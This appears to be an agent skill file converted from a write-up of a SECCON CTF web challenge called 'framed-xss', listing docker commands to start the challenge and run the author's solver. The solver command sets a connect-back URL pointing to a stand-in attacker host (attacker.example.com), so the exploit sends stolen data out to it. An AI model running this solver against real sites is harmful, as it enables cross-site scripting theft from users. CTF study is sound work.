---
id: challenge-framed-xss-8767d7
name: framed-xss
description: In CTFs, "impossible" means "possible". Challenge: http://impossible-leak.seccon.games:3000 Admin bot: http://impossible-leak.seccon.games:1337
category: web
triggers: [framed-xss, xss, my ctf challenges]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-f118afbb90c2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# framed-xss

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-f118afbb90c2.json` (`TECH-AADCEB983A54207B`)
**Source validation:** `imported`

## When to use

- framed-xss
- xss
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Placeholders to review

`BOT_BASE_URL`, `CONNECTBACK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
